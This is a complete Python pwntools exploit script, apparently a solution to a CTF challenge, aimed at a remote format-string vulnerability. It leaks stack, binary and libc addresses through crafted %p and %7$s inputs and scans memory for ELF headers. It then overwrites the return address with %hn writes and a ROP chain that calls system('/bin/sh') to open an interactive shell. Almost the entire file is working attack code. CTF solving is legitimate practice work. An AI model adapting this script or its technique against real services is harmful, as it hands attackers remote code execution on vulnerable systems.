#!/usr/bin/env python3

import time
from pwn import *

context.arch = "amd64"
context.os = "linux"
context.log_level = "debug"

p = remote("pwn-4944273ad0.challenge.xctf.org.cn", 9999, ssl=True)

# leak rsp
p.sendlineafter(b">", b"%p")
rsp = int(p.recvline().strip(), 16)
print(f"rsp: {hex(rsp)}")
ret_addr = rsp - 0x8

# leak elf address
p.sendlineafter(b">", b"aaaa%7$s" + p64(ret_addr))
p.recvuntil(b"aaaa")
printf_ret = u64(p.recv(6).ljust(8, b"\x00"))
print(f"printf_ret: {hex(printf_ret)}")

# find elf base
elf_base = printf_ret & 0xfffffffffffff000
for i in range(5):
    p.sendlineafter(b">", b"aaaa%7$s" + p64(elf_base - i * 0x1000))
    p.recvuntil(b"aaaa")
    magic_num = p.recv(4)
    if magic_num == b"\x7fELF":
        print(f"elf_base: {hex(elf_base - i * 0x1000)}")
        elf_base = elf_base - i * 0x1000
        break

# leak libc address from GOT
got = elf_base + 0x4028
p.sendlineafter(b">", b"aaaa%7$s" + p64(got))
p.recvuntil(b"aaaa")
libc_addr = u64(p.recv(6).ljust(8, b"\x00"))
print(f"libc_addr: {hex(libc_addr)}")

# find libc base
libc_base = libc_addr & 0xfffffffffffff000
for i in range(512):
    p.sendline(b"aaaa%7$s" + p64(libc_base - i * 0x1000))
    p.recvuntil(b"aaaa")
    magic_num = p.recvuntil(b">")
    if b"\x7fELF" in magic_num:
        print(f"libc_base: {hex(libc_base - i * 0x1000)}")
        libc_base = libc_base - i * 0x1000
        break

# offset = libc_addr - libc_base
# print(f"offset: {hex(offset)}")
# p.sendline(b"aaaa%7$s" + p64(libc_addr))

libc_elf = ELF("./libc6_2.35-0ubuntu3.8_amd64.so")
libc_rop = ROP(libc_elf)
pop_rdi = libc_base + libc_rop.find_gadget(["pop rdi", "ret"]).address
ret = libc_base + libc_rop.find_gadget(["ret"]).address
binsh = libc_base + next(libc_elf.search(b"/bin/sh"))
system = libc_base + libc_elf.symbols["system"]

# overwrite return address to add_rsp_0x28
add_rsp_0x28 = libc_base + 0x8A4C9
num1 = (add_rsp_0x28 & 0xffff)
num2 = ((add_rsp_0x28 >> 16) & 0xffff)
num3 = ((add_rsp_0x28 >> 32) & 0xffff)
payload = b"%" + str(num1).rjust(5, " ").encode() + b"c%12$hn%" + str((num2 - num1) & 0xffff).rjust(5, " ").encode() + b"c%13$hn%" + str((num3 - num2) & 0xffff).rjust(5, " ").encode() + b"c%14$hna" + p64(add_rsp_0x28) + p64(ret_addr) + p64(ret_addr + 2) + p64(ret_addr + 4) + p64(0) * 2 + p64(ret) + p64(pop_rdi) + p64(binsh) + p64(system)
p.sendline(payload)

p.interactive()